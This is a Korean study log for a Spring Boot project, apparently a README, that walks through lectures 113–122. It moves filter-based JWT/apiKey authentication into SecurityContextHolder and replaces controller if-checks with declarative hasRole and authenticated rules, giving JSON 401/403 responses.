**테스트 수 변화**: 88 (053) → 90 (056) → 92 (057) → 92 (058) → 93 (059) → 94 (060) → 97 (061) → 98 (062) → 99 (063) → 99 (064) → 101 (065) → 105 (066) → 107 (067) → 110 (068) → 112 (069) → 114 (070) → 118 (071) → 119 (072) → **123 (073)**

**Postman CLI**: requests 22 · assertions 26 (V4 끝) → 24 · 29 (062, 재발급) → 27 · 32 (066, 관리자) → 28 · 33 (067) → **requests 28 · assertions 34 · failed 0** (073)

![Postman CLI V5: 회원(재발급 포함)·관리자·로그아웃 폴더 Pass, requests 28 · assertions 34 · failed 0](docs/images/postman-cli-v5.png)

**V5 를 마친 상태 — "준비 중"**
- 인증: 필터가 먼저 하고(틀리면 입구컷), 컨트롤러의 `rq.getActor()` 가 **한 번 더** 합니다(중복).
- 인가: 시큐리티 설정은 `permitAll` 그대로, 관리자·작성자 확인은 컨트롤러·엔티티의 `if` 문.
- 시큐리티는 아직 "누가 로그인했는지" 모릅니다(`SecurityContextHolder` 가 비어 있음).

**범위 밖 (113강~)**: 필터가 인증 결과를 `SecurityContextHolder` 에 저장, `rq.getActor()` 는 거기서 꺼내기만, `authorizeHttpRequests`·`hasRole` 로 관리자 경로 인가,
시큐리티 기본 401/403 응답을 RsData 로(EntryPoint·AccessDeniedHandler), CORS, 쿠키 `Secure`·`SameSite`, 운영 로그 레벨 분리

# V6 — 스프링 시큐리티로 인증 결과 전달 · 선언적 인가 (113~122강)

> 4부 「스프링 시큐리티」 계속 · 스펙 [`SPEC-V6.md`](SPEC-V6.md) · 이슈 #62~#69.
> V5 의 커스텀 필터가 확인한 신원을 **시큐리티에게 알리고**, 컨트롤러의 인가 `if` 문을 `SecurityConfig` 의 **선언**으로 옮깁니다.

### 113강 · 왜 우리 필터가 UsernamePasswordAuthenticationFilter 보다 앞인가 (설명 강의)

| 시큐리티 기본 | 우리가 원하는 것 |
|---|---|
| 1. 요청 | 1. 요청 |
| | 2. **CustomAuthenticationFilter** — 우리 방식(apiKey·JWT)으로 인증하고, 결과를 시큐리티가 이해하는 모양으로 **저장** (114강) |
| 2. `UsernamePasswordAuthenticationFilter` — 로그인 폼(username·password) 인증. 우리 방식을 모른다 | 3. 〃 — 이미 인증됐으면 할 일이 없다 (우리는 로그인 폼을 안 쓴다) |
| 3. 인가 (`AuthorizationFilter`) | 4. 인가 — 2 에서 저장한 정보를 보고 판단 |
| 4. 컨트롤러 | 5. 컨트롤러 |

인가 필터는 "**앞에서 누군가 저장해 둔 인증 정보**" 를 보고 판단합니다. 그래서 우리 필터는 인가 필터보다 반드시 앞이어야 하고,
시큐리티의 인증 필터 자리(`UsernamePasswordAuthenticationFilter`) 앞에 두는 것이 관례입니다. (위치 자체는 V5 [070](#070--customauthenticationfilter-를-시큐리티-체인에-끼우기-로그-레벨-debug) 에서 이미 잡았습니다)

## 078 · 필터 인증 성공을 SecurityContextHolder 에 알린다

> 변경분: [`077...078`](https://github.com/zoek1211/auth/compare/077...078) · 강의 113~114강 · 강사 [`114`](https://github.com/jhs512/p-14181-2/tree/114)

V5 의 필터는 신원을 확인하고도 **혼자만 알고** 있었습니다. 시큐리티 입장에서는 모든 요청이 여전히 "익명" 입니다.
이제 확인한 회원을 시큐리티가 아는 말(`UserDetails` → `Authentication`)로 바꿔 **`SecurityContextHolder`** 에 적어 둡니다.

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/078/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — 인증 성공 끝에 `setAuthentication(member)`
- [`CustomAuthenticationFilterTest`](https://github.com/zoek1211/auth/blob/078/src/test/java/com/back/global/security/CustomAuthenticationFilterTest.java) (신규)
  - t1 올바른 apiKey → **다음 필터에서** `SecurityContextHolder` 에 username `user1` 인 인증 정보가 있다
  - t2 인증 정보 없음 → 필터는 통과시키지만 컨텍스트는 비어 있다

**핵심 코드**

```java
// CustomAuthenticationFilter (078) — authenticate() 의 맨 끝, 인증 성공 후
private void setAuthentication(Member member) {
    // 시큐리티 기본 사용자 클래스. 비밀번호는 쓰지 않는다 — 신원 확인은 이미 우리가 끝냈다 (116강)
    UserDetails user = new User(
            member.getUsername(),
            "",
            List.of()            // 권한은 아직 없음 (관리자 권한은 118강)
    );

    // 권한 목록을 받는 생성자 = "인증 완료"(isAuthenticated() == true) 토큰
    Authentication authentication = new UsernamePasswordAuthenticationToken(
            user,                  // principal: 누구인가
            user.getPassword(),    // credentials: 무엇으로 증명했나 (쓰지 않음)
            user.getAuthorities()  // 무엇을 할 수 있나
    );

    // 이 줄 이후부터 시큐리티는 이 요청을 "인증된 사용자의 요청" 으로 본다
    SecurityContextHolder.getContext().setAuthentication(authentication);
}
```

```java
// CustomAuthenticationFilterTest (078) — 요청이 끝나면 컨텍스트가 비워지므로, "다음 필터" 자리에서 엿본다
FilterChain next = (req, res) -> {
    passed.set(true);
    seen.set(SecurityContextHolder.getContext().getAuthentication());
};
customAuthenticationFilter.doFilter(request, response, next);
```

**실행 확인** — 시큐리티 로그를 TRACE 로 켜고(`--logging.level.org.springframework.security=TRACE`) 두 요청을 비교했습니다.

![apiKey 요청은 AnonymousAuthenticationFilter 가 "이미 인증됨" 이라 건너뛰고, 인증 정보 없는 요청은 anonymousUser 로 채운다](docs/images/filter-security-context.png)

- 인증 성공 요청: 뒤에 오는 `AnonymousAuthenticationFilter` 가 **"Did not set ... since already authenticated"** — 우리가 적어 둔 `user1` 을 시큐리티가 읽었습니다.
- 인증 정보 없는 요청: 아무도 적지 않았으니 `AnonymousAuthenticationFilter` 가 **`anonymousUser`** 로 채웁니다. 인가 단계는 이 둘을 구분할 수 있게 됐습니다.

**코드 읽기 — 114강**
- **왜 알려 줘야 하나?** 시큐리티는 `Member` 도, JWT 도, apiKey 도 모릅니다. 우리가 확인한 결과를 **시큐리티의 언어로 번역**해 주지 않으면 인가(119강~)를 맡길 수 없습니다.
  시큐리티의 로그인 폼으로 로그인했다면 시큐리티가 스스로 하는 일인데, 우리는 JWT 방식이라 직접 합니다.
- **`SecurityContextHolder`** = "이 요청을 보낸 사람이 누구인지" 적어 두는 **요청별 메모장**입니다.
  1. 요청이 들어오면 비어 있음 → 2. 인증 단계에서 기록(우리 필터) → 3. 인가 단계에서 읽음 → 4. 요청이 끝나면 비움.
  요청마다(스레드마다) 따로 있으므로 동시에 여러 사람이 요청해도 섞이지 않습니다.
- **`UsernamePasswordAuthenticationToken` 생성자 두 개**: `(principal, credentials)` 는 "확인 전인 로그인 시도", `(principal, credentials, authorities)` 는 "확인 끝난 인증" 입니다.
  우리는 이미 확인했으므로 세 인자 생성자를 씁니다.
- **테스트를 MockMvc 로 안 한 이유**: MockMvc 응답을 받았을 때는 이미 `SecurityContextHolderFilter` 가 메모장을 비운 뒤입니다. 필터를 직접 실행하고 "다음 필터" 람다에서 그 순간을 봅니다.
  직접 실행했으니 비우는 일도 테스트가 합니다(`@AfterEach clearContext()`) — 안 비우면 같은 스레드의 다음 테스트에 인증 정보가 남습니다.

**남은 문제** — 시큐리티 기본 `User` 에는 **username 뿐**입니다. 우리 회원의 id·이름(name)을 담을 곳이 없습니다 → 079

**확인**
- `./gradlew test` — 125개 통과 (2개 추가)
- bootRun(8081, 메모리 DB) → curl + TRACE 로그 (위 캡처)

## 079 · SecurityUser — 회원 id·name 을 담는 시큐리티 사용자

> 변경분: [`078...079`](https://github.com/zoek1211/auth/compare/078...079) · 강의 115~117강 · 강사 [`115`](https://github.com/jhs512/p-14181-2/tree/115)

시큐리티 기본 `User` 에는 username·password·권한만 있습니다. 우리 회원의 **id** 와 **name** 도 담도록 상속한 `SecurityUser` 를 만듭니다.

**바꾼 점**
- [`SecurityUser`](https://github.com/zoek1211/auth/blob/079/src/main/java/com/back/global/security/SecurityUser.java) (신규) — `extends User` + `id`, `name`
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/079/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — `new User(...)` → `new SecurityUser(id, username, name, 권한)`
- [`CustomAuthenticationFilterTest`](https://github.com/zoek1211/auth/blob/079/src/test/java/com/back/global/security/CustomAuthenticationFilterTest.java)
  - t3 apiKey 로 인증 → principal 이 `SecurityUser`, id·username·name 이 DB 의 회원과 같고 비밀번호는 빈 값
  - t4 accessToken 으로 인증(DB 조회 없음) → id·name 이 토큰 payload 에서 채워진다

**핵심 코드**

```java
// SecurityUser (079)
@Getter
public class SecurityUser extends User {
    private final int id;        // 시큐리티 User 에 없는 칸
    private final String name;   // 〃

    public SecurityUser(int id, String username, String name, Collection<? extends GrantedAuthority> authorities) {
        // REST API + JWT 방식에서는 비밀번호를 쓸 일이 없다 → 빈 값 (부모 생성자는 null 을 허용하지 않는다)
        super(username, "", authorities);
        this.id = id;
        this.name = name;
    }
}
```

```java
// CustomAuthenticationFilter.setAuthentication (079)
UserDetails user = new SecurityUser(
        member.getId(),
        member.getUsername(),
        member.getName(),
        List.of()            // 권한은 아직 없음 (118강)
);
```

**실행 확인**

![TRACE 로그의 Principal 이 com.back.global.security.SecurityUser](docs/images/filter-security-user.png)

**코드 읽기 — 115~117강**
- **왜 상속하나?** 시큐리티는 `UserDetails` 라는 **약속(인터페이스)** 만 알면 됩니다. 그 약속을 지키는 기본 구현이 `User` 이고,
  우리는 칸 두 개를 더 붙인 자식 클래스를 넘깁니다. 시큐리티는 여전히 `UserDetails` 로 다루고, 우리는 꺼낼 때 `SecurityUser` 로 봅니다(123강에서 사용).
- **116강 · "비밀번호가 없는데 어떻게 시큐리티가 인증하지?"** — 오해입니다. **인증(신원 확인)은 시큐리티가 하지 않습니다.**
  우리 필터가 apiKey·JWT 로 이미 끝냈고, `SecurityUser` 는 그 결과를 시큐리티가 이해하는 모양으로 **옮겨 적은 것**뿐입니다.
  JWT 방식에서는 시큐리티의 인증/인가 기능 중 **인가만** 씁니다.
- **117강 · 시큐리티가 말하는 인증·인가·로그인**

  | 용어 | 시큐리티에서의 의미 | 이 저장소에서 하는 곳 |
  |---|---|---|
  | 인증 | **매 요청마다** 요청에 실린 인증 정보가 유효한지 확인하고 "이 요청을 보낸 너는 누구니?" 를 정하는 일 | `CustomAuthenticationFilter` |
  | 인가 | 인증 뒤 "네가 가진 권한으로 **이 URL** 에 들어갈 수 있니?" 를 정하는 일 | 119강부터 `SecurityConfig` |
  | 로그인 | username·password 를 보내 **인증 정보(apiKey·토큰)를 받아 오는** 일 | `POST /api/v1/members/login` |

  - **인증 ≠ 로그인.** 로그인은 한 번, 인증은 요청마다입니다.
  - 글 수정 때 "작성자 본인인가?" 를 확인하는 것도 넓은 의미의 인가지만, **시큐리티가 말하는 인가는 URL(페이지) 접근 권한뿐**입니다.
    그래서 작성자 확인(`checkActorCanModify` 등, 030)은 V6 이후에도 엔티티·컨트롤러에 남습니다.

**남은 문제** — 권한 목록이 비어 있습니다. 시큐리티는 누가 **관리자**인지 모릅니다 → 080

**확인**
- `./gradlew test` — 127개 통과 (2개 추가)
- bootRun → curl + TRACE 로그 (위 캡처)

## 080 · 관리자는 ROLE_ADMIN 권한

> 변경분: [`079...080`](https://github.com/zoek1211/auth/compare/079...080) · 강의 118강 · 강사 [`118`](https://github.com/jhs512/p-14181-2/tree/118)

시큐리티가 인가를 하려면 "이 사람이 **무엇을 할 수 있는지**"(권한)도 알아야 합니다. 관리자면 `ROLE_ADMIN` 권한을 함께 적어 줍니다.

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/080/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — `member.isAdmin()` 이면 `ROLE_ADMIN`, 아니면 빈 목록
- [`CustomAuthenticationFilterTest`](https://github.com/zoek1211/auth/blob/080/src/test/java/com/back/global/security/CustomAuthenticationFilterTest.java)
  - t5 admin → `[ROLE_ADMIN]`, user1 → `[]`
  - t6 accessToken 으로 인증한 admin(DB 조회 없음)도 `ROLE_ADMIN`

**핵심 코드**

```java
// CustomAuthenticationFilter.setAuthentication (080)
// "ROLE_" 접두사 = 역할(role)이라는 시큐리티의 이름 규칙. hasRole("ADMIN") 은 "ROLE_ADMIN" 을 찾는다 (119강)
Collection<? extends GrantedAuthority> authorities = member.isAdmin()
        ? List.of(new SimpleGrantedAuthority("ROLE_ADMIN"))
        : List.of();

UserDetails user = new SecurityUser(member.getId(), member.getUsername(), member.getName(), authorities);
```

**실행 확인**

![admin 은 Granted Authorities=[ROLE_ADMIN], user1 은 빈 목록. user1 의 403-1 은 아직 컨트롤러가 낸 것](docs/images/filter-role-admin.png)

**코드 읽기 — 118강**
- **권한 = 문자열 목록**: 시큐리티는 권한을 `GrantedAuthority`(사실상 문자열 하나)의 목록으로 다룹니다. `SimpleGrantedAuthority("ROLE_ADMIN")` 이 가장 단순한 구현입니다.
- **`ROLE_` 접두사**: 시큐리티는 권한 중 `ROLE_` 로 시작하는 것을 **역할(role)** 로 봅니다. `hasRole("ADMIN")` 은 내부에서 `ROLE_` 을 붙여 `ROLE_ADMIN` 을 찾습니다.
  (접두사 없이 그대로 비교하는 쪽은 `hasAuthority("ROLE_ADMIN")`)
- **관리자 판단 규칙은 여전히 한 곳**: `Member.isAdmin()`(093, username 이 `admin`·`system`). 필터는 그 결과를 시큐리티의 말로 옮길 뿐입니다.
  accessToken 으로 만든 회원(`new Member(id, username, name)`, 057)에도 username 이 있어 그대로 판단됩니다 → t6.

**남은 문제** — 시큐리티가 권한을 **알기만** 하고 아직 아무것도 막지 않습니다(전부 `permitAll`). 관리자 확인은 여전히 컨트롤러의 `if` → 081

**확인**
- `./gradlew test` — 129개 통과 (2개 추가)
- bootRun → curl + TRACE 로그 (위 캡처)

## 081 · /api/*/adm/** 은 hasRole("ADMIN") — 시큐리티 기본 실패 응답 재현

> 변경분: [`080...081`](https://github.com/zoek1211/auth/compare/080...081) · 강의 119강 · 강사 [`119`](https://github.com/jhs512/p-14181-2/tree/119), [`119-2`](https://github.com/jhs512/p-14181-2/tree/119-2)

이제 시큐리티가 권한을 압니다. 관리자 경로를 **설정 한 줄**로 막습니다. 다만 실패했을 때 **무엇을 응답할지는 아직 정하지 않은** 상태라
시큐리티·스프링 부트의 기본 응답이 나갑니다. 이 중간 상태를 테스트로 고정해 두고, 082 에서 우리 계약으로 되돌립니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/081/src/main/java/com/back/global/security/SecurityConfig.java) — `.requestMatchers("/api/*/adm/**").hasRole("ADMIN")` 를 `"/**"` **위에**
- 테스트 (그 시점 계약으로 — 강사 `119-2` 도 handler 확인을 지웠다)
  - [`ApiV1AdmMemberControllerTest`](https://github.com/zoek1211/auth/blob/081/src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java) t3·t4 일반 회원 → 403, **handler 없음**, 본문 빈 값 / t6 인증 없음 → **403**
  - [`ApiV1AdmPostControllerTest`](https://github.com/zoek1211/auth/blob/081/src/test/java/com/back/domain/post/post/controller/ApiV1AdmPostControllerTest.java) t2 같은 내용

**핵심 코드**

```java
// SecurityConfig (081)
.authorizeHttpRequests(
        auth -> auth
                .requestMatchers("/favicon.ico").permitAll()
                .requestMatchers("/h2-console/**").permitAll()
                // "*" = 경로 한 칸(v1, v2 ...), "**" = 그 아래 몇 칸이든 → /api/v1/adm/members/1 도 해당
                .requestMatchers("/api/*/adm/**").hasRole("ADMIN")   // ROLE_ADMIN 이 있어야 (080)
                .requestMatchers("/**").permitAll()
                .anyRequest().authenticated()
)
```

**실행 확인** — 막히긴 하지만 응답 모양이 우리 것이 아닙니다.

![user1·인증 없음 모두 403 + 스프링 부트 기본 오류 JSON. 인증 없음에는 JSESSIONID 쿠키까지](docs/images/curl-adm-security-default.png)

- Postman CLI — requests 28 · assertions 34 · **failed 1** (`관리자 / 회원 다건 - 일반 회원 (403-1)` 의 `resultCode` 가 없다) → 082 에서 해결

**코드 읽기 — 119강**
- **규칙 순서가 전부다**: `authorizeHttpRequests` 는 **위에서부터 처음 맞는 규칙 하나만** 적용합니다.
  `"/api/*/adm/**"` 줄이 `"/**"` 아래에 있으면 `"/**"` 가 먼저 맞아 `permitAll` → 관리자 검사가 아예 일어나지 않습니다. 좁은 규칙을 위에 둡니다.
- **`*` 와 `**`**: `*` 는 경로 **한 칸**(`/api/v1/adm/...`, `/api/v2/adm/...`), `**` 는 **몇 칸이든**(`/members`, `/members/1`, `/posts/count`).
  `/api/adm/...` 처럼 가운데 칸이 빠지면 해당하지 않습니다.
- **컨트롤러에 가지 않는다**: 테스트의 handler 가 null 입니다. 093 에서는 컨트롤러 안의 `if (!actor.isAdmin())` 가 거절했지만,
  이제는 시큐리티의 인가 필터(`AuthorizationFilter`, 체인의 마지막)가 먼저 거절합니다.
- **왜 응답이 이렇게 나오나?**
  - 권한 없음(`AccessDeniedException`): 기본 `AccessDeniedHandler` 가 `response.sendError(403)` → 서블릿 컨테이너가 `/error` 로 넘김 → 스프링 부트 기본 오류 JSON.
    MockMvc 에는 이 `/error` 단계가 없어서 테스트에서는 **본문이 빈 값**입니다.
  - 인증 없음: "로그인하러 가세요" 를 담당하는 **`AuthenticationEntryPoint`** 를 정하지 않았습니다. 로그인 폼·HTTP Basic 도 꺼 두었으니
    시큐리티는 기본 `Http403ForbiddenEntryPoint` 를 써서 **403** 을 줍니다. 401(누군지 모름)과 403(누군지 알지만 안 됨)이 구분되지 않습니다.
  - `JSESSIONID`: 시큐리티가 "로그인 후 원래 가려던 곳으로 돌려보내려고" 요청을 세션에 저장(`RequestCache`)했습니다. 폼 로그인을 위한 기본 동작으로, 우리 API 에는 의미가 없습니다.

**남은 문제** — 실패 응답이 우리 계약(`401-1 로그인 후 이용해주세요.` / `403-1 권한이 없습니다.`)이 아니다 → 082

**확인**
- `./gradlew test` — 129개 통과 (관리자 테스트 4개를 이 시점 계약으로 수정)
- bootRun → curl (위 캡처), Postman CLI 1건 실패(예상된 남은 문제)

## 082 · 시큐리티 인증·인가 실패 응답을 RsData JSON 으로

> 변경분: [`081...082`](https://github.com/zoek1211/auth/compare/081...082) · 강의 119강 · 강사 [`119-3`](https://github.com/jhs512/p-14181-2/tree/119-3)

시큐리티가 막을 때 **무엇을 응답할지**를 정합니다. 인증이 없으면 `AuthenticationEntryPoint` 가 401-1, 권한이 모자라면 `AccessDeniedHandler` 가 403-1.
응답 모양이 93강(컨트롤러가 거절하던 때)과 같아져서 클라이언트 입장에서는 계약이 그대로입니다. 다만 이제 **컨트롤러에 가기 전에** 나갑니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/082/src/main/java/com/back/global/security/SecurityConfig.java) — `.exceptionHandling(...)` 에 EntryPoint·AccessDeniedHandler
- 테스트
  - `ApiV1AdmMemberControllerTest` t3·t4·t6, `ApiV1AdmPostControllerTest` t2 — 다시 403-1 / 401-1 JSON (handler 는 여전히 없음)
  - [`SecurityConfigTest`](https://github.com/zoek1211/auth/blob/082/src/test/java/com/back/global/security/SecurityConfigTest.java) **t15** — 두 응답 모두 `application/json;charset=UTF-8`, 한글 msg 가 바이트 수준에서 깨지지 않음

**핵심 코드**

```java
// SecurityConfig (082)
.exceptionHandling(
        exceptionHandling -> exceptionHandling
                // 인증 안 된 요청(익명)이 인증이 필요한 곳에 왔을 때 — "로그인하러 가세요" 담당
                .authenticationEntryPoint(
                        (request, response, authException) -> {
                            response.setContentType("application/json;charset=UTF-8"); // 한글 깨짐 방지 (073 과 같은 이유)
                            response.setStatus(401);
                            response.getWriter().write("""
                                    {
                                        "resultCode": "401-1",
                                        "msg": "로그인 후 이용해주세요."
                                    }
                                    """);
                        }
                )
                // 인증은 됐지만 권한이 모자랄 때 — "누군지 알지만 안 된다"
                .accessDeniedHandler(
                        (request, response, accessDeniedException) -> {
                            response.setContentType("application/json;charset=UTF-8");
                            response.setStatus(403);
                            response.getWriter().write("""
                                    {
                                        "resultCode": "403-1",
                                        "msg": "권한이 없습니다."
                                    }
                                    """);
                        }
                )
);
```

**실행 확인**

![user1 → 403-1 JSON, 인증 없음 → 401-1 JSON. 둘 다 UTF-8](docs/images/curl-adm-security-json.png)

- Postman CLI — requests 28 · assertions 34 · failed **0** (081 의 실패 1건 해결)

**코드 읽기 — 119-3**
- **둘의 차이**

  | | 언제 | 응답 | 폼 로그인이라면 |
  |---|---|---|---|
  | `AuthenticationEntryPoint` | 익명(인증 정보 없음)인데 인증이 필요한 곳 | 401-1 | 로그인 페이지로 리다이렉트 |
  | `AccessDeniedHandler` | 인증은 됐는데 권한(`ROLE_ADMIN`)이 없음 | 403-1 | 403 오류 페이지 |

- **람다 하나 = 인터페이스 하나**: 두 자리 모두 메서드가 하나뿐인 인터페이스(함수형 인터페이스)라 클래스를 따로 만들지 않고 람다로 넘깁니다.
- **왜 `GlobalExceptionHandler` 가 아니라 여기서?** 시큐리티의 거절은 **필터**에서 일어납니다. `@RestControllerAdvice` 는 컨트롤러(DispatcherServlet) 안의 예외만 잡습니다(073 과 같은 이유).
- **같은 JSON 을 쓰는 곳이 셋**: 필터(401-2·401-3, 073), EntryPoint, AccessDeniedHandler. 강사 코드도 각자 문자열을 씁니다.
  고정 문구라 지금은 괜찮지만, 모양이 바뀌면 세 곳을 함께 고쳐야 합니다 (SPEC-V6 Open Question 2).
- **`JSESSIONID` 는 여전히 생긴다**: 익명 요청이 막히면 시큐리티가 "로그인 후 돌아올 곳" 을 세션에 저장합니다(`RequestCache`). 응답 모양과는 별개의 동작이고 강의 범위 밖이라 그대로 둡니다.

**남은 문제** — 관리자 컨트롤러에는 이제 **도달하지 못하는** `if (!actor.isAdmin())` 코드가 남아 있다 → 083

**확인**
- `./gradlew test` — 130개 통과 (1개 추가, 관리자 테스트 4개를 다시 RsData 계약으로)
- bootRun → curl (위 캡처), Postman CLI 통과

## 083 · 관리자 액션의 수동 인가 코드 제거

> 변경분: [`082...083`](https://github.com/zoek1211/auth/compare/082...083) · 강의 119강 · 강사 [`119-4`](https://github.com/jhs512/p-14181-2/tree/119-4)

이제 도달할 수 없는 `rq.getActor()` + `if (!actor.isAdmin())` 를 관리자 컨트롤러에서 지웁니다. 93강부터 기다려 온 "속 시원한" 순간입니다.

**바꾼 점**
- [`ApiV1AdmMemberController`](https://github.com/zoek1211/auth/blob/083/src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java) — `Rq` 필드, 두 액션의 인증·인가 세 줄 제거
- [`ApiV1AdmPostController`](https://github.com/zoek1211/auth/blob/083/src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java) — 같음
- 테스트: `ApiV1AdmMemberControllerTest` **t7**, `ApiV1AdmPostControllerTest` **t3** — 두 컨트롤러에 `Rq` 타입 필드가 없다(리플렉션). 기존 403-1·401-1 테스트는 손대지 않고 통과

**핵심 코드**

```java
// ApiV1AdmPostController — 082
public AdmPostCountResBody count() {
    Member actor = rq.getActor();                       // 인증

    if (!actor.isAdmin())                               // 인가
        throw new ServiceException("403-1", "권한이 없습니다.");

    return new AdmPostCountResBody(postService.count());
}

// ApiV1AdmPostController — 083: "여기까지 왔다면 관리자다" (SecurityConfig 의 hasRole("ADMIN"))
public AdmPostCountResBody count() {
    return new AdmPostCountResBody(postService.count());
}
```

**실행 확인**

![user1 → 403-1 (시큐리티), admin → 200 (컨트롤러). 계약은 그대로](docs/images/curl-adm-no-manual-check.png)

**코드 읽기 — 119강**
- **선언적 인가**: 093 에서 "관리자 API 가 늘어날수록 복붙이 늘고, 빠뜨리면 누구나 쓸 수 있다" 고 적었습니다.
  이제 규칙은 `SecurityConfig` 의 **한 줄**이고, 새 관리자 API 를 `/api/v1/adm/...` 아래에 만들기만 하면 자동으로 보호됩니다. 빠뜨릴 수가 없습니다.
- **입구컷이 컨트롤러 밖으로**: 95강의 입구컷은 "메서드 맨 앞에서 거절" 이었습니다. 이제는 컨트롤러에 **들어오기 전**(시큐리티 필터)에 거절합니다.
- **테스트를 고치지 않고 통과** = 리팩토링이 안전했다는 증거입니다. 081~082 에서 테스트가 "handler 없음" 을 확인하도록 바꿔 둔 덕분에,
  이 코드를 지워도 관리자 확인이 사라지지 않았음을 테스트가 보장합니다.

**남은 문제** — 관리자 API 만 시큐리티로 옮겼습니다. 글·댓글 작성/수정/삭제와 내 정보는 여전히 컨트롤러의 `rq.getActor()` 가 "로그인했나?" 를 확인합니다 → 084

**확인**
- `./gradlew test` — 132개 통과 (2개 추가)
- bootRun → curl (위 캡처)

## 084 · 로그인 필요 API 를 선언적으로 (/api/*/** authenticated)

> 변경분: [`083...084`](https://github.com/zoek1211/auth/compare/083...084) · 강의 120~121강 · 강사 [`120`](https://github.com/jhs512/p-14181-2/tree/120), [`120-2`](https://github.com/jhs512/p-14181-2/tree/120-2), [`121`](https://github.com/jhs512/p-14181-2/tree/121), [`121-2`](https://github.com/jhs512/p-14181-2/tree/121-2)

관리자 다음은 "로그인했나?" 입니다. **공개 API 만 골라 허용**하고, 나머지 `/api/*/**` 는 인증이 있어야 들어가게 합니다.
비로그인으로 글을 쓰면 이제 컨트롤러가 아니라 시큐리티가 401-1 을 줍니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/084/src/main/java/com/back/global/security/SecurityConfig.java) — 규칙 표를 아래처럼. `"/**" permitAll` 은 사라지고 마지막이 `anyRequest().permitAll()`
- 테스트
  - 비로그인 401-1 테스트 7개(글 작성·수정·삭제, 댓글 작성·수정·삭제, 내 정보) — handler 확인을 **handler 없음**으로 (강사 `120-2` 와 같은 수정)
  - [`SecurityConfigTest`](https://github.com/zoek1211/auth/blob/084/src/test/java/com/back/global/security/SecurityConfigTest.java)
    - t10 — 401-1 을 낸 곳이 컨트롤러 → 시큐리티 인가로 (설명·handler 없음 확인)
    - **t16** 비로그인 공개 API(조회 4종, 가입, `/v3/api-docs`) → 컨트롤러까지 간다
    - **t17** 비로그인 `PUT·DELETE /posts/1`, `POST /posts/1/comments`, `/members/me`, `/posts/abc` → 401-1, 컨트롤러 미도달

**핵심 코드**

```java
// SecurityConfig (084) — 위에서부터 처음 맞는 규칙 하나만
.authorizeHttpRequests(
        auth -> auth
                // 비로그인도 쓰는 조회 API. GET 만 — 같은 URL 의 PUT·DELETE 는 아래 authenticated 로 간다
                .requestMatchers(
                        HttpMethod.GET,
                        "/api/*/posts",
                        "/api/*/posts/{id:\\d+}",          // {id:\\d+} = 숫자만
                        "/api/*/posts/{postId:\\d+}/comments",
                        "/api/*/posts/{postId:\\d+}/comments/{id:\\d+}"
                ).permitAll()
                .requestMatchers("/api/*/members/login", "/api/*/members/logout").permitAll()
                .requestMatchers(HttpMethod.POST, "/api/*/members").permitAll()   // 가입
                .requestMatchers("/api/*/adm/**").hasRole("ADMIN")                // 119강
                .requestMatchers("/api/*/**").authenticated()                     // 그 밖의 API 는 로그인 필요
                .anyRequest().permitAll()                                         // Swagger·H2 콘솔·favicon·/error
)
```

| 요청 | 처음 맞는 규칙 | 비로그인 결과 |
|---|---|---|
| `GET /api/v1/posts/1` | GET 공개 목록 | 200 |
| `PUT /api/v1/posts/1` | (GET 이 아님) → `/api/*/**` | 401-1 |
| `GET /api/v1/posts/abc` | (숫자 아님) → `/api/*/**` | 401-1 |
| `POST /api/v1/members` | POST 가입 | 201 |
| `GET /api/v1/members/me` | `/api/*/**` | 401-1 |
| `GET /api/v1/adm/members` | `/api/*/adm/**` | 401-1 (인증 없음) / user1 은 403-1 |
| `GET /swagger-ui/index.html` | `anyRequest()` | 200 |

**실행 확인**

![비로그인 글 작성 → ExceptionTranslationFilter 가 entry point 로 보내 401-1, 컨트롤러는 실행되지 않음. 공개 조회는 그대로](docs/images/curl-authenticated-api.png)

- Postman CLI — requests 28 · assertions 34 · failed 0

**121강 실험 — 글 상세를 회원만 보게 했다가 원상복구** (강사도 되돌리는 실험이라 커밋 없이 캡처만. V5 의 107강과 같은 방식)

공개 목록에서 `"/api/*/posts/{id:\\d+}"` **한 줄만** 지웠습니다.

![한 줄을 지우자 비로그인 글 단건이 401-1, 로그인하면 200, 목록은 여전히 공개](docs/images/curl-121-experiment.png)

컨트롤러는 한 글자도 바꾸지 않았는데 "글 상세는 회원만" 이라는 **정책**이 바뀌었습니다. 인가가 코드(if 문)가 아니라 **설정(선언)** 이 됐다는 뜻입니다. 확인 후 원래대로 되돌렸습니다(강사 `121-2`).

**코드 읽기 — 120~121강**
- **기본이 잠김(deny by default)**: `/api/*/**` 를 `authenticated()` 로 두면 **새 API 는 처음부터 로그인 필요**입니다. 공개하려면 위 목록에 **일부러** 넣어야 합니다.
  반대로 "기본 공개, 필요한 것만 잠금" 이면 잠그는 걸 깜빡한 API 가 그대로 열립니다. 실수했을 때 덜 위험한 쪽을 기본값으로 둡니다.
- **메서드까지 적는 이유**: `/api/v1/posts/1` 은 GET(조회)·PUT(수정)·DELETE(삭제)가 같은 URL 입니다. `HttpMethod.GET` 을 빼면 수정·삭제까지 공개 규칙에 맞아 버립니다.
- **`{id:\\d+}`**: 경로 변수에 정규식을 붙여 숫자만 맞게 합니다. 자바 문자열이라 `\d` 를 `\\d` 로 씁니다.
- **favicon·H2 콘솔 줄이 사라진 이유**: 마지막 `anyRequest().permitAll()` 이 API 가 아닌 모든 것을 허용하므로 따로 적을 필요가 없습니다(강사 코드와 같음).
- **공개 URL 목록이 두 곳**: 필터의 `PERMIT_ALL_URIS`(108강)와 여기의 `permitAll`. 역할이 다릅니다 —
  필터 목록은 "인증 정보를 **읽지도 않는다**"(로그인 요청에 낡은 쿠키가 있어도 401-3 이 나지 않게), 여기는 "**막지 않는다**" 입니다.
  예를 들어 글 목록은 필터가 읽기는 하지만(로그인했으면 누군지 알아 두고) 막지는 않습니다.
